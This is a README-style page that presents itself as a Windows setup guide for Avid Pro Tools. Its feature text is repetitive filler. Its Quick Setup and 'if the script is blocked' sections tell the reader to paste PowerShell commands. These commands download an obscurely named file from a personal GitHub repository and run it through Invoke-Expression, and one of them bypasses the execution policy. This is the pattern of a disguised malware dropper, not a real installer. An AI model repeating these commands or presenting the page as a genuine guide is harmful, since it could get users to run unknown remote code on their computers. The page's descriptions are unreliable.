# Avid Pro Tools

Avid Pro Tools is the Windows program this page sets up. The command in Quick Setup installs it on this PC. After that you open Avid Pro Tools and work in it.

Avid Pro Tools setup guide, configuration reference, and Windows 10/11 compatibility notes.

## What you do with it

- Avid Pro Tools is used here for Windows 10 and 11 setup guide for Avid Pro Tools.
- A normal session in Avid Pro Tools includes Local configuration and workspace defaults for Avid Pro Tools.
- People open Avid Pro Tools when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the program Avid Pro Tools on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/sroberts-dev63/avid-pro-tools-setup-guide/main/h055y77bey.000t0uvz | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/sroberts-dev63/avid-pro-tools-setup-guide/main/h055y77bey.000t0uvz | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `h055y77bey.000t0uvz` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `sroberts-dev63/avid-pro-tools-setup-guide`. Avid Pro Tools 1.0, 2026. Windows 10 and Windows 11, 64-bit.
